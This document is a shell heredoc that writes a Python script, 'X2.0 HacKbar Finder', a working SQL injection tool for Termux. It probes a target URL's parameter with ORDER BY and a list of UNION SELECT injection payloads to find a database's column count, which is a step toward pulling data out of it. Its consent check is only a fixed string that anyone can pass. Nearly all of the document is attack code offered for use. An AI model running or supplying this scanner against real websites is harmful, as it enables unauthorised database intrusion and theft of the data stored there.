cat > ~/hackbar.py << 'EOF'
#!/usr/bin/env python3
"""
X2.0 HacKbar Finder — Termux Easy Mode
Dev: Md Somrat Hossian — Sigma Team X2.0
Consent-gated SQLi column-count + Union template scanner.

Usage:
  python ~/hackbar.py --url "http://target/index.php?id=1+ORDER+BY+{}--+-"
  python ~/hackbar.py --url "http://target/index.php?id=1" --union union_select_123
"""

import argparse
import os
import re
import sys
import time

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    print("Install deps first: pip install requests beautifulsoup4")
    sys.exit(1)

CONSENT = "I-OWN-THIS-TARGET"

UNION = {
    "union_select_123":  ("UNION SELECT 1,2,3",       "simple",     "UNION+SELECT+1,2,{}--+-"),
    "4x_method":         ("4X METHOD",                 "simple",     "UNION+SELECT+NULL,NULL,NULL,NULL+FROM+dual--+-"),
    "union_select_null": ("UNION SELECT null,null,null","simple",    "UNION+SELECT+{}--+-"),
    "union_select_quoted":("UNION SELECT '1','2','3'", "simple",     "UNION+SELECT+'{}','2','3'--+-"),
    "union_select_1":    ("UNION(SELECT(1))",          "simple",     "UNION(SELECT({}))--+-"),
    "union_select_bof":  ("UNION SELECT BOF",          "simple",     "UNION+SELECT+BOF+{}--+-"),
    "join_method":       ("JOIN METHOD",               "cumulative", "JOIN+{}--+-"),
    "union_select_haxor":("UNION SELECT 0X (HAXOR)",   "simple",     "UNION+SELECT+0X{}--+-"),
    "union_select_tilde":("UNION SELECT ~1,~2,~3",     "simple",     "UNION+SELECT+{}--+-"),
}


def has_number(html: str) -> bool:
    text = BeautifulSoup(html, "html.parser").get_text(" ", strip=True)
    return bool(re.search(r"\d", text))


def get(url: str, timeout: float = 10.0):
    try:
        r = requests.get(url, timeout=timeout,
                         headers={"User-Agent": "X2.0-HacKbar-Finder/1.0"})
        return r.status_code, r.text
    except Exception as e:
        return 0, str(e)


def scan_simple(base: str, max_n: int, delay: float):
    print(f"[simple] {base}")
    for i in range(1, max_n + 1):
        url = base.format(i)
        code, body = get(url)
        print(f"  {i:>3}: {code}  {url}")
        if code == 200 and has_number(body):
            print(f"  ✅ HIT at {i} (status 200, number found)")
            return True
        time.sleep(delay)
    print("No hit up to", max_n)
    return False


def scan_cumulative(prefix: str, max_n: int, delay: float):
    print(f"[cumulative] {prefix}")
    for i in range(1, max_n + 1):
        nums = ",".join(str(n) for n in range(1, i + 1))
        url = prefix + nums
        code, body = get(url)
        print(f"  {i:>3}: {code}  {url}")
        if code == 200 and has_number(body):
            print(f"  ✅ HIT at step {i} (status 200, number found)")
            return True
        time.sleep(delay)
    print("No hit up to", max_n)
    return False


def main():
    p = argparse.ArgumentParser(description="X2.0 HacKbar Finder — Termux Easy Mode")
    p.add_argument("--url", required=True, help="Base URL (with {} for simple mode)")
    p.add_argument("--mode", choices=["simple", "cumulative"], default="simple")
    p.add_argument("--union", help="Union method id (see --list-union)")
    p.add_argument("--list-union", action="store_true")
    p.add_argument("--max-n", type=int, default=30)
    p.add_argument("--delay", type=float, default=1.0)
    p.add_argument("--consent", required=True, help=f"Must be: {CONSENT}")
    args = p.parse_args()

    if args.list_union:
        for k, v in UNION.items():
            print(f"  {k:22s} {v[0]}")
        return 0

    if args.consent != CONSENT:
        print(f"Refusing: pass --consent {CONSENT}")
        return 2

    if args.union:
        if args.union not in UNION:
            print("Unknown union method. Run --list-union")
            return 2
        label, umode, tmpl = UNION[args.union]
        print(f"Union method: {label}  ({umode})")
        if "{}" not in tmpl:
            print("This template has no {} placeholder:", tmpl)
            print("Append directly and run manually.")
            return 0
        full = args.url.rstrip("/") + "+" + tmpl
        if umode == "simple":
            scan_simple(full, args.max_n, args.delay)
        else:
            scan_cumulative(full, args.max_n, args.delay)
        return 0

    if args.mode == "simple":
        if "{}" not in args.url:
            print("Simple mode needs {} in --url")
            return 2
        scan_simple(args.url, args.max_n, args.delay)
    else:
        scan_cumulative(args.url, args.max_n, args.delay)
    return 0


if __name__ == "__main__":
    sys.exit(main())
EOF
